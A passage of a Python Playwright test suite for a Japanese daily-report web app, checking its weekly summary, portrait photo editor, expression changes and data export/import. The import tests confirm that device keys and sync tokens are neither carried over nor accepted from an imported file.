        self.assertEqual(page.text_content("#weekly-line"), "今週は書かなくていい週だったんだろ。それでいい。")
        self.assertEqual(page.eval_on_selector_all("#summary-moods li", "els => els.map((e) => e.textContent)")[:2], ["月疲れた", "火元気"])  # 調子の帯は出す
        long = {f"2026-11-{d}": {"mood": "normal", "log": "問い合わせの対応と資料の直しで一日が終わった。夕方は会議の準備もした。", "savedAt": d} for d in ("09", "10", "11")}
        page, calls = self.weekly_page(long)
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls[0]["level"], "normal")
        page, calls = self.weekly_page(self.WEEK_REPORTS, fail=True)
        page.wait_for_function("document.getElementById('weekly-status').textContent.includes('作成できませんでした')", timeout=5_000)
        self.assertIn("準備ができていません", page.text_content("#weekly-status"))
        self.assertTrue(page.is_visible("#weekly"))
        page.wait_for_function("document.getElementById('weekly-line').textContent !== ''")
        self.assertEqual(page.text_content("#weekly-line"), "今週の振り返りは用意できなかった。記録は残っている。")
        self.assertIsNone(page.evaluate("localStorage.getItem('db.weekly')"))
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("location.hash = '#report'")
        page.wait_for_timeout(300)
        self.assertEqual(len(calls), 1)  # 開いている間は続けて呼ばない
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init="localStorage.setItem('db.prefs', JSON.stringify({ voice: false, weekly: false }));")
        page.wait_for_timeout(500)
        self.assertEqual(calls, [])
        self.assertTrue(page.is_hidden("#weekly"))

    def portrait_page(self):
        ctx = self.browser.new_context(permissions=["notifications"], viewport={"width": 393, "height": 852})
        self.addCleanup(ctx.close)
        ctx.add_init_script(READY)
        ctx.add_init_script(VISIBILITY)
        page = ctx.new_page()
        errors = []
        page.on("pageerror", lambda e: errors.append(str(e)))
        self.addCleanup(lambda: self.assertEqual(errors, [], "JSエラーが出ている"))
        page.clock.set_fixed_time(datetime(2026, 11, 9, 12, 10, 0))  # 記録のボタンが出ている時刻にそろえる（検査を動かした時刻によって落ちていた）
        page.goto(self.base + "index.html?mode=standalone")
        page.wait_for_function("dialogue !== null", timeout=3_000)
        page.evaluate("location.hash = '#set-kiinichi'")
        page.wait_for_selector("#view-set-kiinichi", state="visible")
        return page

    def choose_photo(self, page, png):
        page.set_input_files("#portrait-file", files=[{"name": "photo.png", "mimeType": "image/png", "buffer": png}])
        page.wait_for_selector("#portrait-editor", state="visible", timeout=5_000)

    def photo_style(self, page):
        return page.get_attribute("#portrait-photo", "style")

    def test_portrait_full_screen_adjusted_on_home_with_ui_clear(self):
        page = self.portrait_page()
        self.assertIn("紋章を出しています", page.text_content("#portrait-state"))
        self.assertTrue(page.is_hidden("#portrait-adjust"))
        # 背景のある横長の画像（2000×1000）→ 長い辺を 1200 に縮め、ホームの画面の上で合わせる
        self.choose_photo(page, make_png(2000, 1000, (40, 120, 90, 255)))
        self.assertEqual(page.evaluate("location.hash"), "#home")
        self.assertTrue(page.is_visible("#view-home"))
        layer = page.locator("#portrait-layer").bounding_box()
        self.assertEqual([layer["x"], layer["y"], layer["width"], layer["height"]], [0, 0, 393, 852])  # 画面いっぱい
        # 画面を覆う：高さ 100%、幅は (2/1)/(393/852)=433.6%
        self.assertIn("height: 100%", self.photo_style(page))
        self.assertIn("width: 433.5", self.photo_style(page))
        page.fill("#portrait-scale", "150")
        page.dispatch_event("#portrait-scale", "input")
        self.assertEqual(page.text_content("#portrait-scale-value"), "150%")
        self.assertIn("scale(1.5)", self.photo_style(page))
        # 部品の透け具合：セリフの面の地が透ける（文字はそのまま）
        before = page.evaluate("getComputedStyle(document.querySelector('#view-home .dialogue')).backgroundColor")
        page.fill("#portrait-clear", "40")
        page.dispatch_event("#portrait-clear", "input")
        self.assertEqual(page.text_content("#portrait-clear-value"), "40%")
        self.assertEqual(page.evaluate("document.body.style.getPropertyValue('--ui-clear')"), "0.4")
        self.assertNotEqual(before, page.evaluate("getComputedStyle(document.querySelector('#view-home .dialogue')).backgroundColor"))
        # 画面のどこを触っても絵が動く。画面の幅の 1/10 右へ → +10%。部品（タブ）は押せない
        page.mouse.move(196, 300)
        page.mouse.down()
        page.mouse.move(196 + 39.3, 300, steps=4)
        page.mouse.up()
        # 板を隠して全体を見る → 戻す
        page.click("#portrait-editor-hide")
        self.assertTrue(page.is_hidden("#portrait-editor-panel"))
        self.assertTrue(page.is_visible("#view-home .record-dock"))
        page.mouse.click(118, 825)  # 「予定」のタブの位置。合わせている間は押せない
        self.assertEqual(page.evaluate("location.hash"), "#home")
        page.click("#portrait-editor-show")
        self.assertTrue(page.is_visible("#portrait-editor-panel"))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        conf = json.loads(page.evaluate("localStorage.getItem('db.portrait')"))
        self.assertEqual([conf["w"], conf["h"], conf["alpha"], conf["scale"], conf["y"], conf["ui"]], [1200, 600, False, 1.5, 0, 40])
        self.assertAlmostEqual(conf["x"], 10, delta=0.5)
        # 保存したらホームのまま。読み込み直しても同じ置き方・透け具合
        for reload in (False, True):
            if reload:
                page.reload()
                page.wait_for_function("dialogue !== null")
            self.assertEqual(page.evaluate("location.hash"), "#home")
            page.wait_for_function("document.getElementById('portrait').dataset.art === 'photo'", timeout=5_000)
            self.assertTrue(page.is_visible("#portrait-photo"))
            self.assertEqual(page.get_attribute("#portrait", "role"), "img")
            self.assertIn("scale(1.5)", self.photo_style(page))
            # 紋章は写真の後ろに、写真なしのときの紋章の枠と同じ所に固定で出す（D-131）
            page.wait_for_timeout(400)
            em = page.evaluate("""() => { const e = document.getElementById('portrait-emblem'), p = document.getElementById('portrait').getBoundingClientRect(), r = e.getBoundingClientRect();
              return [getComputedStyle(e).backgroundImage.includes('canopy-emblem'), [r.left, r.top, r.width, r.height].map(Math.round), [p.left, p.top, p.width, p.height].map(Math.round),
                e.compareDocumentPosition(document.getElementById('portrait-photo')) & Node.DOCUMENT_POSITION_FOLLOWING]; }""")
            self.assertTrue(em[0])
            self.assertEqual(em[1], em[2])
            self.assertTrue(em[3])  # 写真より奥（先に描く）
            self.assertIn("left: 60%", self.photo_style(page))
            self.assertEqual(page.evaluate("document.body.style.getPropertyValue('--ui-clear')"), "0.4")
            self.assertTrue(page.is_visible("#view-home .stage-mark"))  # 縦書きの英字・吊り線も写真があるときに出す（D-131 ④）
            self.assertNotEqual(page.evaluate("getComputedStyle(document.querySelector('#view-home .stage'), '::before').display"), "none")
            # 記録のボタン（「…」も）の地も透ける。縁は輪として残る（D-068）
            for sel in ("#record-acts .act", "#records-more"):
                fill = page.evaluate("(s) => getComputedStyle(document.querySelector(s), '::before').backgroundColor", sel)
                self.assertRegex(fill, r"(rgba\(|color\(srgb).* 0\.[0-9]+\)$", sel)  # 透けている（不透明度が 1 未満）
                self.assertEqual(page.evaluate("(s) => getComputedStyle(document.querySelector(s)).backgroundColor", sel), "rgba(0, 0, 0, 0)")
                self.assertIn("evenodd", page.evaluate("(s) => getComputedStyle(document.querySelector(s), '::after').clipPath", sel))
            # 部品は押せる（合わせていないとき）
            self.assertEqual(page.evaluate("getComputedStyle(document.getElementById('portrait-layer')).pointerEvents"), "none")
        # 位置と大きさをあとから直す。「やめる」なら変わらず設定に戻る
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#portrait-adjust")
        page.wait_for_selector("#portrait-editor", state="visible")
        self.assertEqual(page.input_value("#portrait-scale"), "150")
        self.assertEqual(page.input_value("#portrait-clear"), "40")
        page.click("#portrait-center")
        self.assertEqual(page.input_value("#portrait-scale"), "100")
        page.click("#portrait-cancel")
        self.assertEqual(page.evaluate("location.hash"), "#set-kiinichi")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.portrait')"))["scale"], 1.5)
        page.wait_for_function("document.getElementById('portrait-photo').style.transform.includes('scale(1.5)')")
        # 合わせている途中にほかの画面へ移ったら、保存せずにやめる
        page.click("#portrait-adjust")
        page.wait_for_selector("#portrait-editor", state="visible")
        page.evaluate("location.hash = '#tasks'")
        page.wait_for_selector("#portrait-editor", state="hidden")
        self.assertFalse(page.evaluate("document.body.classList.contains('portrait-edit')"))
        # 紋章に戻す（確認のあと）
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#portrait-reset")
        page.click("#confirm-ok")
        page.wait_for_function("document.getElementById('portrait').dataset.art === 'none'")
        self.assertIsNone(page.evaluate("localStorage.getItem('db.portrait')"))
        self.assertFalse(page.evaluate("document.body.classList.contains('has-photo')"))
        self.assertEqual(page.evaluate("document.body.style.getPropertyValue('--ui-clear')"), "0")
        self.assertEqual(page.get_attribute("#portrait", "aria-hidden"), "true")
        self.assertTrue(page.is_hidden("#portrait-reset"))

    def test_move_export_and_import(self):
        """引っ越し（D-152）：前の URL のアプリで書き出したファイルを、新しい URL のアプリ（保存先が別）で読み込むと、
        日報・設定・立ち絵の写真が移る。端末の鍵と予約の控えは移さない。新しいほうで登録した端末の鍵は残る。違うファイルは何も変えない"""
        import base64
        old = ("localStorage.setItem('db.reports', JSON.stringify({ '2026-11-09': { mood: 'good', log: '資料作り', savedAt: 1 } }));"
               "localStorage.setItem('db.prefs', JSON.stringify({ voice: false, tone: 'friend' }));"
               "localStorage.setItem('phase0.appToken', 'tok-old');"
               "localStorage.setItem('db.sync', JSON.stringify({ url: 'https://script.google.com/macros/s/x/exec', token: 'sync-old' }));"
               "localStorage.setItem('db.notify', JSON.stringify({ k: { at: 1, body: 'x' } }));"
               "localStorage.setItem('push.server', 'v2'); localStorage.setItem('push.device', JSON.stringify({ id: 'dev-old-0123456789ab', secret: 'devsecret-old' }));")
        page = self.clock_page(10, 0, query="#system", init_script=old)
        png = base64.b64encode(make_png(40, 60, (40, 120, 90, 255))).decode()
        page.evaluate("""(b) => { const bin = atob(b); const u = new Uint8Array(bin.length); for (let i = 0; i < bin.length; i++) u[i] = bin.charCodeAt(i);
          return Portrait.putAll({ portrait: new Blob([u], { type: 'image/png' }) }); }""", png)
        page.evaluate("navigator.canShare = undefined")  # 共有のシートが無い所はダウンロード
        with page.expect_download() as dl:
            page.click("#move-export")
        self.assertRegex(dl.value.suggested_filename, r"^kiinichi-hikkoshi-20261109\.json$")
        body = open(dl.value.path(), encoding="utf-8").read()
        for secret in ("tok-old", "sync-old", "db.sync", "script.google.com", "db.notify", "devsecret-old", "dev-old", "push.server"):  # 招待で登録した端末の鍵（D-171 ⑦）と控えの送り先（D-200）も移さない
            self.assertNotIn(secret, body)
        moved = json.loads(body)
        self.assertEqual(moved["kind"], "kiinichi-move")
        self.assertTrue(moved["portrait"].startswith("data:image/png;base64,"))
        self.assertIn("書き出しました", page.text_content("#move-status"))

        new = self.clock_page(10, 0, query="#system", init_script="if (!sessionStorage.getItem('x')) { sessionStorage.setItem('x', '1'); localStorage.setItem('push.device', JSON.stringify({ id: 'dev-new-0123456789ab', secret: 'devsecret-new' })); localStorage.setItem('db.reports', JSON.stringify({ '2026-11-08': { mood: 'tired', log: '新しい側', savedAt: 1 } })); }")
        new.set_input_files("#move-file", files=[{"name": "bad.json", "mimeType": "application/json", "buffer": b'{"kind":"other"}'}])
        new.wait_for_function("document.getElementById('move-status').textContent.includes('引っ越しのファイルではありません')", timeout=3_000)
        new.set_input_files("#move-file", files=[{"name": "m.json", "mimeType": "application/json", "buffer": body.encode()}])
        new.wait_for_selector("#confirm", state="visible")
        self.assertIn("置き換えます", new.text_content("#confirm-text"))
        new.click("#confirm-cancel")
        self.assertIn("新しい側", new.evaluate("localStorage.getItem('db.reports')"))
        new.set_input_files("#move-file", files=[{"name": "m.json", "mimeType": "application/json", "buffer": body.encode()}])
        new.wait_for_selector("#confirm", state="visible")
        with new.expect_navigation():
            new.click("#confirm-ok")
        new.wait_for_function("dialogue !== null", timeout=3_000)
        reports = json.loads(new.evaluate("localStorage.getItem('db.reports')"))
        self.assertEqual(list(reports), ["2026-11-09"])
        self.assertEqual(json.loads(new.evaluate("localStorage.getItem('db.prefs')"))["tone"], "friend")
        self.assertEqual(json.loads(new.evaluate("localStorage.getItem('push.device')"))["secret"], "devsecret-new")
        self.assertIsNone(new.evaluate("localStorage.getItem('phase0.appToken')"))  # 前の送信サーバーの合言葉は起動時に消す（D-185）
        self.assertIsNone(new.evaluate("localStorage.getItem('db.notify')"))
        self.assertGreater(new.evaluate("Portrait.getBlob().then((b) => b ? b.size : 0)"), 0)

    MOVE_REPORTS = {"2026-11-08": {"mood": "tired", "log": "この端末の日報", "savedAt": 1}}

    def move_file(self, data, portrait=None):
        body = json.dumps({"kind": "kiinichi-move", "v": 1, "at": "2026-11-09T00:00:00.000Z", "data": data, "portrait": portrait})
        return [{"name": "m.json", "mimeType": "application/json", "buffer": body.encode()}]

    def test_move_import_ignores_device_key_and_sync_target_in_file(self):
        """引っ越しのファイルに端末の鍵やスプレッドシートの送り先・合言葉が入っていても使わない（D-200 ①）。この端末で設定したものはそのまま残る"""
        data = {
            "db.reports": json.dumps({"2026-11-09": {"mood": "good", "log": "ファイルの日報", "savedAt": 1}}),
            "db.sync": json.dumps({"url": "https://script.google.com/macros/s/file/exec", "token": "file-token", "dirty": True}),
            "push.device": json.dumps({"id": "dev-file-0123456789a", "secret": "file-secret"}),
            "db.notify": json.dumps({"k": {"at": 1, "body": "x"}}),
        }
        own_sync = {"url": "https://script.google.com/macros/s/own/exec", "token": "own-token"}
        own_dev = {"id": "dev-own-0123456789ab", "secret": "own-secret"}
        for own in (True, False):  # 設定済みの端末・まだ何も設定していない端末
            with self.subTest(own=own):
                init = "localStorage.setItem('db.reports', %s);" % json.dumps(json.dumps(self.MOVE_REPORTS))
                if own:
                    init += "localStorage.setItem('db.sync', %s); localStorage.setItem('push.device', %s);" % (json.dumps(json.dumps(own_sync)), json.dumps(json.dumps(own_dev)))
                page = self.clock_page(10, 0, query="#system", init_script="if (!sessionStorage.getItem('x')) { sessionStorage.setItem('x', '1'); %s }" % init)
                page.set_input_files("#move-file", files=self.move_file(data))
                page.wait_for_selector("#confirm", state="visible")
                with page.expect_navigation():
                    page.click("#confirm-ok")
                page.wait_for_function("dialogue !== null", timeout=3_000)
                self.assertIn("ファイルの日報", page.evaluate("localStorage.getItem('db.reports')"))
                stored = page.evaluate("JSON.stringify(localStorage)")
                for bad in ("s/file/exec", "file-token", "file-secret", "dev-file"):
                    self.assertNotIn(bad, stored)
                if own:
                    sync = json.loads(page.evaluate("localStorage.getItem('db.sync')"))
                    self.assertEqual((sync["url"], sync["token"]), (own_sync["url"], own_sync["token"]))
                    self.assertEqual(json.loads(page.evaluate("localStorage.getItem('push.device')"))["secret"], "own-secret")

    def test_move_import_failure_keeps_current_data(self):
        """読み込みの途中で保存できなくなっても（容量・画像の保存の失敗）、この端末のデータは元のまま残る（D-200 ②）"""
        import base64
        png = "data:image/png;base64," + base64.b64encode(make_png(4, 4, (40, 120, 90, 255))).decode()
        small = json.dumps({"2026-11-09": {"mood": "good", "log": "ファイルの日報", "savedAt": 1}})
        cases = {
            "容量": (self.move_file({"db.reports": small, "db.big": "あ" * 6_000_000}), ""),
            "画像": (self.move_file({"db.reports": small}, png), "IDBObjectStore.prototype.put = () => { throw new Error('put'); }"),
        }
        kept = "JSON.stringify(Object.entries(localStorage).filter(([k]) => k !== 'db.lastSeen').sort())"  # 最後に使った時刻は、表示中に1分ごとに変わる（引っ越しでは扱わない）
        for name, (files, broken) in cases.items():
            with self.subTest(name):
                page = self.clock_page(10, 0, query="#system", init_script="localStorage.setItem('db.reports', %s); localStorage.setItem('db.prefs', JSON.stringify({ tone: 'friend' }));" % json.dumps(json.dumps(self.MOVE_REPORTS)))
                if broken:
                    page.evaluate("() => { %s }" % broken)
                before = page.evaluate(kept)
                page.set_input_files("#move-file", files=files)
                page.wait_for_selector("#confirm", state="visible")
                page.click("#confirm-ok")
                page.wait_for_function("document.getElementById('move-status').textContent.includes('この端末のデータは元のままです')", timeout=10_000)
                self.assertEqual(page.evaluate(kept), before)

    def test_portrait_adjust_and_save_keeps_image(self):
        """「位置と大きさ」→「保存」のあとも画像が出る。位置だけ変えたときは保存済みの画像を入れ直さない（2026-11-19 の実機の不具合）"""
        page = self.portrait_page()
        self.choose_photo(page, make_png(800, 1200, (40, 120, 90, 255)))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        page.evaluate("""() => { window.__puts = 0; const put = IDBObjectStore.prototype.put;
          IDBObjectStore.prototype.put = function (...a) { window.__puts++; return put.apply(this, a); }; }""")
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#portrait-adjust")
        page.wait_for_selector("#portrait-editor", state="visible")
        page.fill("#portrait-scale", "150")
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        self.assertEqual(page.evaluate("window.__puts"), 0)
        page.wait_for_function("document.getElementById('portrait-photo').naturalWidth > 0", timeout=3_000)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.portrait')"))["scale"], 1.5)
        # 選び直したときは画像を保存する（中身を写してから）
        page.evaluate("location.hash = '#set-kiinichi'")
        self.choose_photo(page, make_png(600, 600, (200, 120, 90, 255)))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        self.assertEqual(page.evaluate("window.__puts"), 1)
        page.wait_for_function("document.getElementById('portrait-photo').naturalWidth > 0", timeout=3_000)

    def test_portrait_touch_spots_placed_saved_and_hit(self):
        """触る場所の印（D-083 ②）：部位を選んで画像を押すと印。手は2つまで（3つ目は近いほうを置き直す）。大きさ・消す。保存して、ホームでその所を触るとその部位"""
        page = self.portrait_page()
        self.choose_photo(page, make_png(800, 1200, (40, 120, 90, 255)))
        self.assertTrue(page.is_hidden("#portrait-spot-layer"))
        page.click("#portrait-mode-spots")
        self.assertTrue(page.is_visible("#portrait-spots-panel"))
        self.assertEqual(page.evaluate("getComputedStyle(document.querySelector('#view-home .dialogue')).visibility"), "hidden")  # 部品を隠して画像だけ
        page.click("#portrait-editor-hide")
        self.assertEqual(page.text_content("#portrait-spot-hint"), "「頭」の印を置きます")
        page.click("#portrait-editor-show")
        self.assertTrue(page.is_hidden("#portrait-spot-hint"))
        sizes = page.eval_on_selector_all("#portrait-spots-panel button", "els => els.map(e => [Math.round(e.getBoundingClientRect().width), Math.round(e.getBoundingClientRect().height)])")
        self.assertLessEqual(page.evaluate("document.getElementById('portrait-editor-panel').scrollWidth"), 393)
        self.assertTrue(all(w >= 44 and h >= 44 for w, h in sizes), sizes)
        self.assertTrue(page.is_hidden("#portrait-place-panel"))
        self.assertEqual(page.eval_on_selector_all("#portrait-spot-parts [data-part]", "els => els.map(e => e.textContent)"), ["頭", "顔", "首", "手", "体", "足"])
        r = page.eval_on_selector("#portrait-photo", "e => { const r = e.getBoundingClientRect(); return [r.left, r.top, r.width, r.height]; }")
        at = lambda fx, fy: (r[0] + fx * r[2], r[1] + fy * r[3])
        page.mouse.click(*at(0.5, 0.12))  # 頭（はじめに選ばれている）
        page.click("#portrait-spot-parts [data-part=hand]")
        page.mouse.click(*at(0.3, 0.3))
        page.mouse.click(*at(0.7, 0.3))
        page.mouse.click(*at(0.72, 0.33))  # 3つ目は近いほう（右手）を置き直す
        marks = page.eval_on_selector_all(".portrait-spot", "els => els.map(e => [e.dataset.part, e.classList.contains('on')])")
        self.assertEqual(marks, [["head", False], ["hand", True], ["hand", True]])
        self.assertEqual(page.input_value("#portrait-spot-size"), "5")  # 手の初めの大きさ
        page.fill("#portrait-spot-size", "13")  # スライダーで大きさ（3〜40%。D-087）
        self.assertEqual(page.text_content("#portrait-spot-size-value"), "13%")
        self.assertEqual([page.get_attribute("#portrait-spot-size", k) for k in ("min", "max")], ["3", "40"])
        page.click("#portrait-spot-parts [data-part=foot]")
        self.assertTrue(page.is_disabled("#portrait-spot-clear"))
        page.mouse.click(*at(0.5, 0.2))
        page.click("#portrait-spot-clear")  # 足だけ消える
        self.assertEqual(len(page.query_selector_all(".portrait-spot[data-part=foot]")), 0)
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        saved = json.loads(page.evaluate("localStorage.getItem('db.portrait')"))["spots"]
        self.assertEqual(sorted(saved), ["hand", "head"])
        self.assertAlmostEqual(saved["head"][0]["x"], 0.5, places=2)
        self.assertEqual([round(s["x"], 2) for s in saved["hand"]], [0.3, 0.72])
        self.assertEqual({s["r"] for s in saved["hand"]}, {0.13})
        # ホームでその所を触ると、その部位として受け取る
        page.wait_for_function("document.getElementById('portrait-photo').naturalWidth > 0", timeout=3_000)
        page.evaluate("() => { window.__keys = []; const show = showLine; showLine = (k, o) => { window.__keys.push(k); return show(k, o); }; }")
        r = page.eval_on_selector("#portrait-photo", "e => { const r = e.getBoundingClientRect(); return [r.left, r.top, r.width, r.height]; }")
        page.mouse.click(*at(0.5, 0.12))
        self.assertEqual(page.evaluate("window.__keys[0]"), "touch.head")
        # 印は「位置と大きさ」を開き直しても残り、画像を選び直すと消える
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#portrait-adjust")
        page.click("#portrait-mode-spots")
        self.assertEqual(len(page.query_selector_all(".portrait-spot")), 3)
        page.click("#portrait-cancel")
        self.assertEqual(page.evaluate("getComputedStyle(document.querySelector('#view-home .dialogue')).visibility"), "visible")  # やめると部品が戻る
        self.choose_photo(page, make_png(600, 600, (200, 120, 90, 255)))
        page.click("#portrait-mode-spots")
        self.assertEqual(len(page.query_selector_all(".portrait-spot")), 0)

    def test_portrait_relayout_after_rotation_and_resume(self):
        """横向きのまま開いてから縦に戻ったとき・裏から戻ったときに、立ち絵を今の画面の比で置き直す（2026-11-21 の実機の不具合）"""
        page = self.portrait_page()
        self.choose_photo(page, make_png(800, 1200, (40, 120, 90, 255)))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        page.wait_for_function("document.getElementById('portrait-photo').naturalWidth > 0", timeout=3_000)
        size = lambda: page.eval_on_selector("#portrait-photo", "e => [e.style.width, e.style.height]")
        good = size()
        for ev in ("window.dispatchEvent(new Event('orientationchange'))", "window.dispatchEvent(new Event('pageshow'))",
                   "document.dispatchEvent(new Event('visibilitychange'))"):
            page.evaluate("() => { const i = document.getElementById('portrait-photo'); i.style.width = '30%'; i.style.height = '100%'; }")  # 横向きの比で置いたまま、のつもり
            page.evaluate(ev)
            page.wait_for_timeout(400)
            self.assertEqual(size(), good, ev)

    def test_portrait_broken_image_falls_back_to_emblem(self):
        """保存した画像が読めないときは「？」のままにせず、紋章に戻して選び直しを頼む"""
        page = self.portrait_page()
        self.choose_photo(page, make_png(400, 400, (40, 120, 90, 255)))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        # 保存した画像を出し終えてから壊す（保存のあとの描き直しが、壊した画像を元に戻すことがある）
        page.wait_for_function("(() => { const s = document.getElementById('portrait-photo').src, same = s === window.lastSrc; window.lastSrc = s; return same && s.startsWith('blob:'); })()", polling=200)
        page.evaluate("document.getElementById('portrait-photo').src = 'blob:broken'")
        page.wait_for_function("!document.body.classList.contains('has-photo')", timeout=3_000)
        self.assertTrue(page.is_hidden("#portrait-layer"))
        self.assertIn("もう一度「写真から選ぶ」", page.text_content("#portrait-status"))

    FACE_ALL = ("morning", "work", "worried", "soft", "late")
    FACE_BASE = {"w": 300, "h": 600, "alpha": True, "scale": 1, "x": 0, "y": 0, "ui": 0, "at": 1}

    def face_page(self, faces=FACE_ALL, extra=None, day=9, hour=10, minute=0, colors=None, routes=None, **kw):
        """表情が替わるのは最初から入っている立ち絵だけ（D-236）なので、それがある形で開く。毎日の時刻は前からの既定（起床 7:00・仕事 9:00〜18:30・就寝 23:30）"""
        item = lambda k: {"src": f"img/portrait/{k}-1.png", "w": 300, "h": 600, "alpha": True}
        js = "const PORTRAIT_DEFAULT = %s;" % json.dumps({"base": item("base"), "faces": {k: item(k) for k in faces}})
        def image(route):
            color = (colors or {}).get(route.request.url.split("/")[-1].split("-")[0], (40, 120, 90, 255))
            route.fulfill(status=200, content_type="image/png", body=color if isinstance(color, bytes) else make_png(30, 60, color))
        routes = {**(routes or {}), "**/portrait-default.js": lambda r: r.fulfill(status=200, content_type="text/javascript", body=js), "**/img/portrait/*": image}
        init = "".join("if (!localStorage.getItem('%s')) localStorage.setItem('%s', %s);" % (k, k, json.dumps(json.dumps(v, ensure_ascii=False))) for k, v in (extra or {}).items())
        return self.clock_page(hour, minute, "#home", day=day, init_script=init, routes=routes, **kw)

    FACE_AT = """([when, data, keep]) => { for (const k of ['db.records', 'db.reports', 'db.tasks', ...(keep ? [] : ['db.faceNow'])]) if (!keep || k in data) localStorage.removeItem(k);
      for (const [k, v] of Object.entries(data)) localStorage.setItem(k, JSON.stringify(v)); return Face.update(new Date(when)); }"""

    def test_face_is_chosen_from_time_and_records(self):
        """表情差分（D-219）：時刻と記録から1つ決める。重なったら 心配 → 柔らかい → 深夜 → 仕事中 → 朝"""
        page = self.face_page()
        self.assertEqual(page.evaluate("(() => { const p = plannedMinutes(new Date('2026-11-10T12:00')); return [p.wake, p.work_start, p.work_end, p.sleep]; })()"), [420, 540, 1110, 1410])
        ms = lambda t: int(datetime.fromisoformat(t).timestamp() * 1000)
        rec = lambda day="2026-11-10", **k: {"db.records": {day: {kind: (v if isinstance(v, dict) else {"time": v, "at": 1}) for kind, v in k.items()}}}
        tired = {"db.reports": {"2026-11-09": {"mood": "tired", "savedAt": 1}}}
        cases = [
            ("起床の予定の前", "2026-11-10T06:59", {}, None),
            ("起床の予定から", "2026-11-10T07:00", {}, "morning"),
            ("1時間半たった", "2026-11-10T08:30", {}, None),
            ("寝坊：記録から1時間半", "2026-11-10T08:50", rec(wake="08:45"), "morning"),
            ("早起き：予定の時刻でも記録から数える", "2026-11-10T07:05", rec(wake="05:30"), None),
            ("起床は「今日はなし」", "2026-11-10T07:30", rec(wake={"skipped": True, "at": 1}), None),
            ("仕事の時間帯（記録なし）", "2026-11-10T09:00", {}, "work"),
            ("仕事の時間帯の終わり（記録なし）", "2026-11-10T18:30", {}, None),
            ("朝と仕事中が重なる", "2026-11-10T08:50", rec(wake="08:00", work_start="08:45"), "work"),
            ("仕事終わりを記録した", "2026-11-10T17:00", rec(work_start="09:00", work_end="16:50"), None),
            ("仕事終わりを忘れた：2時間まで", "2026-11-10T20:29", rec(work_start="09:00"), "work"),
            ("仕事終わりを忘れた：2時間で戻す", "2026-11-10T20:30", rec(work_start="09:00"), None),
            ("仕事は「今日はなし」", "2026-11-10T11:00", rec(work_start={"skipped": True, "at": 1}), None),
            ("休みの日", "2026-11-14T11:00", {}, None),
            ("休みの日に仕事を始めた", "2026-11-14T19:59", rec("2026-11-14", work_start="10:00"), "work"),
            ("休みの日：8時間＋2時間で戻す", "2026-11-14T20:00", rec("2026-11-14", work_start="10:00"), None),
            ("就寝の時刻", "2026-11-10T23:59", {}, None),
            ("就寝を30分過ぎた（0時から深夜）", "2026-11-11T00:00", {}, "late"),
            ("3:59 まで深夜（就寝を記録しても）", "2026-11-11T03:59", rec(sleep="23:40"), "late"),
            ("4:00 からは次の日", "2026-11-11T04:00", {}, None),
            ("日報を保存した", "2026-11-10T21:29", {"db.reports": {"2026-11-10": {"mood": "good", "formAt": ms("2026-11-10T21:00")}}}, "soft"),
            ("日報の保存から30分", "2026-11-10T21:30", {"db.reports": {"2026-11-10": {"mood": "good", "formAt": ms("2026-11-10T21:00")}}}, None),
            ("仕事中にタスクを完了した", "2026-11-10T11:10", {"db.tasks": [{"id": "a", "title": "x", "done": True, "doneAt": ms("2026-11-10T11:00"), "createdAt": 1}]}, "soft"),
            ("疲れた日に日報を保存した", "2026-11-10T21:00", {"db.reports": {"2026-11-10": {"mood": "tired", "formAt": ms("2026-11-10T20:59")}}}, "worried"),
            ("前の日が「疲れた」の朝", "2026-11-10T07:30", tired, "worried"),
            ("前の日が「疲れた」でも、朝の間だけ", "2026-11-10T08:30", tired, None),
            ("前の日が「疲れた」でも、今日の調子を選んだら", "2026-11-10T07:30", {"db.reports": {**tired["db.reports"], "2026-11-10": {"mood": "good", "savedAt": 1}}}, "morning"),
        ]
        for name, when, data, want in cases:
            with self.subTest(name):
                self.assertEqual(page.evaluate(self.FACE_AT, [when, data, False]), want)
        # 早く寝る人：就寝の30分後から。記録したら出さない。朝方に寝る人は、昼まで続けない
        early = {"db.routineOverrides": {"2026-11-10": {"sleep": "22:00"}}}
        page = self.face_page(extra=early)
        got = [page.evaluate(self.FACE_AT, [w, d, False]) for w, d in (("2026-11-10T22:29", {}), ("2026-11-10T22:30", {}), ("2026-11-10T22:40", rec(sleep="22:10")))]
        self.assertEqual(got, [None, "late", None])
        page = self.face_page(faces=["late"], extra={"db.routineOverrides": {"2026-11-10": {"sleep": "05:00"}}})
        self.assertEqual([page.evaluate(self.FACE_AT, [f"2026-11-10T{t}", {}, False]) for t in ("05:10", "05:30", "11:29", "11:30", "20:00")], [None, "late", "late", None, None])

    def test_face_tired_two_hours_missing_images_and_hold(self):
        """「疲れた」を選んでから2時間。画像のない表情は飛ばす。強い表情へはすぐ、弱い表情へは変えてから10分たってから（D-219）"""
        page = self.face_page(day=10)
        at = lambda t, data=None, keep=True: page.evaluate(self.FACE_AT, [f"2026-11-10T{t}", data or {}, keep])
        good, tired = ({"db.reports": {"2026-11-10": {"mood": m, "savedAt": 1}}} for m in ("good", "tired"))
        self.assertEqual([at("20:40", good, False), at("20:41", tired), at("22:40"), at("22:41")], [None, "worried", "worried", None])
        # 選び直したら、そこから2時間
        self.assertEqual([at("22:50", good), at("22:55", tired), at("23:50"), at("23:59")], [None, "worried", "worried", "worried"])
        # 弱い表情へ戻すのは10分たってから
        task = {"db.tasks": [{"id": "a", "title": "x", "done": True, "doneAt": int(datetime(2026, 11, 10, 11, 0).timestamp() * 1000), "createdAt": 1}]}
